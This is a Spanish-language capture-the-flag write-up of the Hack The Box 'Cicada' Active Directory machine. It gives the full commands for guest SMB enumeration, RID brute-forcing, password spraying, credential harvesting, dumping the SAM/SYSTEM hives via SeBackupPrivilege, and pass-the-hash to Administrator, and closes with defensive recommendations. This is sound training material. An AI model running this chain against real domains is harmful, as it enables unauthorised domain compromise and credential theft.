# Cicada — Hack The Box

**Plataforma:** Hack The Box
**Dificultad:** 🟢 Fácil
**SO:** Windows (Active Directory)
**Autor de la máquina:** No confirmado en las capturas
**Fecha de resolución:** 2026
**Técnicas:** SMB anónimo (`guest`) · Contraseña por defecto filtrada en recurso HR · `--rid-brute` para enumerar usuarios sin lista previa · Password spraying (`netexec`) · `rpcclient querydispinfo` — contraseña filtrada en el campo `description` · Script de backup con credencial en texto plano · Abuso de **`SeBackupPrivilege`** (Backup Operators) · `secretsdump` sobre hives SAM/SYSTEM → pass-the-hash → Administrator

---

## Índice
1. [Reconocimiento](#1-reconocimiento)
2. [Enumeración](#2-enumeración)
3. [Acceso inicial](#3-acceso-inicial)
4. [Obtención de shell](#4-obtención-de-shell)
   - [Escalada de privilegios](#escalada-de-privilegios)
5. [Post-explotación y flags](#5-post-explotación-y-flags)
6. [Lección aprendida y recomendaciones defensivas](#6-lección-aprendida-y-recomendaciones-defensivas)
7. [Flujo de ataque](#7-flujo-de-ataque)

---

## 1. Reconocimiento

```bash
ping -c 2 10.129.231.149
```

![](Imagenes/01-ping.png)

TTL 127 → sistema Windows.

Escaneo completo de puertos TCP:

```bash
nmap -sS -Pn -vvv --min-rate 5000 --open -n -p- -oN AllPorts 10.129.231.149
```

![](Imagenes/02-nmap-allports.png)

```bash
enum-nmap AllPorts
```

![](Imagenes/03-enum-nmap-herramienta-propia.png)

> 💡 13 puertos abiertos: **53 (DNS), 88 (Kerberos), 135/139/445 (RPC/SMB), 389/636/3268/3269 (LDAP/LDAPS/Global Catalog), 464 (kpasswd), 5985 (WinRM)** — el conjunto característico de un **controlador de dominio de Active Directory**.

Escaneo de versión y scripts por defecto:

```bash
nmap -sS -Pn -sCV -T5 -n -p53,88,135,139,389,445,464,593,636,3268,3269,5985,64105 -oN Ports 10.129.231.149
```

![](Imagenes/04-nmap-version-servicios-dominio-cicada.png)

```
389/tcp open  ldap  Microsoft Windows Active Directory LDAP (Domain: cicada.htb, Site: Default-First-Site-Name)
ssl-cert: Subject: commonName=CICADA-DC.cicada.htb
```

> 💡 Dominio **`cicada.htb`**, controlador de dominio **`CICADA-DC`**.

Añadimos el dominio al `/etc/hosts`:

![](Imagenes/05-etc-hosts-cicada.png)

## 2. Enumeración

```bash
kerbrute userenum --dc 10.129.231.149 --domain cicada.htb /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt
```

![](Imagenes/06-kerbrute-userenum-guest-administrator.png)

Solo se confirman `guest` y `administrator` con una wordlist genérica — probamos acceso anónimo por SMB:

```bash
netexec smb cicada.htb -u guest -p '' --shares
```

![](Imagenes/07-netexec-smb-guest-shares-hr.png)

```
[+] cicada.htb\guest:
HR    READ
```

> 💡 El recurso **`HR`** admite lectura con la cuenta `guest` (sin contraseña) — acceso anónimo real, no solo una sesión nula.

```bash
smbclient //10.129.231.149/HR -U 'guest'
get "Notice from HR.txt"
```

![](Imagenes/08-smbclient-hr-guest-notice-hr-txt.png)

![](Imagenes/09-notice-from-hr-password-default.png)

```
Your default password is: Cicada$M6Corpb*@Lp#nZp!8
```

> 💡 Una nota de bienvenida para nuevos empleados, dejada en un recurso de solo lectura accesible de forma anónima, revela la **contraseña por defecto** que la empresa asigna a las cuentas nuevas.

Como no tenemos un listado de usuarios reales, usamos `--rid-brute` para enumerarlos a partir de sus RID (funciona con la sesión `guest`, sin necesidad de una wordlist):

```bash
netexec smb cicada.htb -u guest -p '' --rid-brute
```

![](Imagenes/10-netexec-rid-brute-usuarios.png)

```
1104: CICADA\john.smoulder
1105: CICADA\sarah.dantelia
1106: CICADA\michael.wrightson
1108: CICADA\david.orelious
1601: CICADA\emily.oscars
```

Guardamos los nombres de usuario y confirmamos que son cuentas válidas en Kerberos:

![](Imagenes/11-fichero-users-diccionario.png)
![](Imagenes/12-kerbrute-userenum-users-confirmados.png)

## 3. Acceso inicial — password spraying y filtración en `description`

Probamos la contraseña por defecto filtrada contra todos los usuarios encontrados:

```bash
netexec smb cicada.htb -u users -p 'Cicada$M6Corpb*@Lp#nZp!8' --continue
```

![](Imagenes/13-netexec-spray-password-default-michael-wrightson.png)

```
[+] cicada.htb\michael.wrightson:Cicada$M6Corpb*@Lp#nZp!8
```

Con esta credencial, enumeramos el dominio vía RPC:

```bash
rpcclient -U "michael.wrightson" 10.129.231.149
enumdomusers
```

![](Imagenes/14-rpcclient-enumdomusers-michael-wrightson.png)

```bash
querydispinfo
```

![](Imagenes/15-rpcclient-querydispinfo-david-orelious-password.png)

```
Account: david.orelious   Desc: Just in case I forget my password is aRt$Lp#7t*VQ!3
```

> 💡 El campo `description` de la cuenta `david.orelious`, visible para cualquiera que pueda consultar el directorio, contiene literalmente su contraseña anotada como recordatorio — el mismo tipo de error que la nota de HR, pero esta vez dentro del propio directorio.

```bash
netexec smb cicada.htb -u users -p 'aRt$Lp#7t*VQ!3' --continue
```

![](Imagenes/16-netexec-spray-password-david-orelious-valida.png)

```
[+] cicada.htb\david.orelious:aRt$Lp#7t*VQ!3
```

## 4. Obtención de shell

```bash
netexec smb cicada.htb -u 'david.orelious' -p 'aRt$Lp#7t*VQ!3' --shares
```

![](Imagenes/17-netexec-smb-shares-david-orelious-dev.png)

```
DEV   READ
```

```bash
smbclient //10.129.231.149/DEV -U 'david.orelious'
get Backup_script.ps1
```

![](Imagenes/18-smbclient-dev-backup-script-ps1.png)

![](Imagenes/19-backup-script-ps1-password-emily-oscars.png)

```powershell
$username = "emily.oscars"
$password = ConvertTo-SecureString "Q!3@Lp#M6b*7t*Vt" -AsPlainText -Force
```

> 💡 Un script de backup, pensado para ejecutarse de forma desatendida, incluye las credenciales de `emily.oscars` **en texto plano** directamente en el código — un patrón habitual en tareas programadas y scripts de automatización.

```bash
netexec smb cicada.htb -u 'emily.oscars' -p 'Q!3@Lp#M6b*7t*Vt'
netexec winrm cicada.htb -u 'emily.oscars' -p 'Q!3@Lp#M6b*7t*Vt'
```

![](Imagenes/20-netexec-winrm-emily-oscars-pwn3d.png)

```
WINRM  [+] cicada.htb\emily.oscars:Q!3@Lp#M6b*7t*Vt (Pwn3d!)
```

```bash
evil-winrm -u 'emily.oscars' -p 'Q!3@Lp#M6b*7t*Vt' -i 10.129.231.149
```

![](Imagenes/21-evil-winrm-login-emily-oscars.png)

```
cd Desktop
ls
```

![](Imagenes/22-user-txt-desktop-emily-oscars.png)

`user.txt` (34 bytes) confirmado — primera flag.

## Escalada de privilegios

```
whoami /all
```

![](Imagenes/23-whoami-all-sebackupprivilege.png)

```
BUILTIN\Backup Operators
SeBackupPrivilege   Back up files and directories   Enabled
SeRestorePrivilege  Restore files and directories    Enabled
```

> 💡 `emily.oscars` es miembro de **Backup Operators**, con **`SeBackupPrivilege`**/**`SeRestorePrivilege`** habilitados — permite leer cualquier fichero del sistema, incluidos los hives protegidos del registro, saltándose las ACL de NTFS normales.

Volcamos los hives SAM y SYSTEM (locales), posible gracias a ese privilegio:

```
reg save hklm\sam C:\temp\sam.hive
reg save hklm\system C:\temp\system.hive
```

![](Imagenes/24-reg-save-sam-system.png)

```
download sam.hive
download system.hive
```

![](Imagenes/25-download-sam-system-hives.png)

```bash
impacket-secretsdump -sam sam.hive -system system.hive LOCAL
```

![](Imagenes/26-secretsdump-sam-local-hash-administrator.png)

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:<hash NT>:::
```

Pass-the-hash con el hash de **Administrator**:

```bash
evil-winrm -u 'Administrator' -H '<hash NT>' -i 10.129.231.149
```

![](Imagenes/27-evil-winrm-pth-administrator.png)

## 5. Post-explotación y flags

```
cd Desktop
ls
```

![](Imagenes/28-root-txt-desktop-administrator.png)

`root.txt` (34 bytes) confirmado en el escritorio de Administrator — compromiso total del dominio acreditado.

## 6. Lección aprendida y recomendaciones defensivas

| Vulnerabilidad | Dónde | Impacto |
|----------------|-------|---------|
| Recurso SMB `HR` legible de forma anónima (`guest`) | Puerto 445 | Filtración de la contraseña por defecto asignada a cuentas nuevas |
| Enumeración de usuarios por fuerza bruta de RID, sin necesitar lista previa | SMB anónimo | Permite construir un diccionario de cuentas reales del dominio sin wordlist |
| Contraseña anotada en el campo `description` de una cuenta de AD | Directorio (RPC/LDAP) | Cualquiera con una sesión autenticada mínima recupera la contraseña en claro |
| Script de backup con credenciales en texto plano en un recurso compartido | Share `DEV` | Filtra la contraseña de una cuenta con acceso WinRM |
| Cuenta de bajo privilegio miembro de `Backup Operators` | `emily.oscars` | `SeBackupPrivilege`/`SeRestorePrivilege` permiten volcar hives del registro y obtener el hash de Administrator |

- Nunca dejar recursos SMB legibles de forma anónima, ni siquiera "solo lectura"; auditar periódicamente qué comparte cada host sin autenticación.
- No distribuir contraseñas por defecto en texto plano en ficheros accesibles; forzar el cambio de contraseña antes de conceder cualquier acceso de red.
- No anotar contraseñas en campos de texto libre de Active Directory (`description`, `info`, etc.) — son legibles por cualquier cuenta con permisos de lectura básicos del directorio.
- Nunca incluir credenciales en texto plano dentro de scripts; usar un gestor de secretos o, como mínimo, una credencial cifrada y almacenada fuera del propio script.
- Restringir estrictamente la pertenencia al grupo `Backup Operators` — equivale, en la práctica, a poder leer cualquier archivo del sistema, incluidos los hives SAM/SYSTEM.

## 7. Flujo de ataque

```mermaid
flowchart TD
    A["Enumerar SMB con sesión anónima/guest"] --> B{"¿Hay algún recurso\nlegible sin autenticación?"}
    B -- no --> Z["Buscar otro vector"]
    B -- sí --> C["Revisar su contenido en\nbusca de notas, backups\no documentos internos"]
    C --> D{"¿Contiene una contraseña\npor defecto o política\nde la empresa?"}
    D -- no --> E
    D -- sí --> E["Enumerar usuarios reales\n(RID brute-force si no hay\nlista previa)"]
    E --> F["Probar esa contraseña contra\ntodas las cuentas (spraying)"]
    F --> G{"¿Alguna cuenta la acepta?"}
    G -- no --> Z
    G -- sí --> H["Enumerar el directorio con\nesa cuenta (rpcclient/LDAP)"]
    H --> I{"¿Algún campo de texto libre\n(description, info...) contiene\notra contraseña filtrada?"}
    I -- sí --> F
    I -- no --> J["Revisar los recursos SMB\naccesibles con la nueva cuenta"]
    J --> K{"¿Hay scripts o ficheros de\nconfiguración con credenciales\nen texto plano?"}
    K -- sí --> F
    K -- no --> L["Buscar otra vía"]
    F --> M{"¿La cuenta válida tiene\nacceso WinRM?"}
    M -- sí --> N["Shell inicial"]
    N --> O{"¿Pertenece a un grupo con\nprivilegios especiales\n(Backup Operators)?"}
    O -- no --> P["Buscar otra vía de escalada"]
    O -- sí, SeBackupPrivilege --> Q["Volcar hives SAM/SYSTEM\ncon reg save"]
    Q --> R["secretsdump LOCAL →\nhash de Administrator"]
    R --> S["Pass-the-hash →\ncompromiso total"]
```

> 💡 **El porqué de cada paso:** cada credencial filtrada en esta máquina aparece en un sitio distinto — una nota de bienvenida, un campo de descripción del directorio, un script de backup — por eso conviene repetir el ciclo "enumerar con lo que tengo → probar la credencial nueva contra todo → enumerar más" en cada salto, en vez de asumir que una sola filtración agota las pistas disponibles. `SeBackupPrivilege` merece revisión sistemática en cualquier shell de Windows: si está habilitado, volcar SAM/SYSTEM locales es casi siempre el camino más directo a un hash reutilizable.

---

*Writeup por [Arabot](https://github.com/Caan31) · Hack The Box · 2026*
*¿Te ha ayudado? Dale una ⭐ al repositorio.*
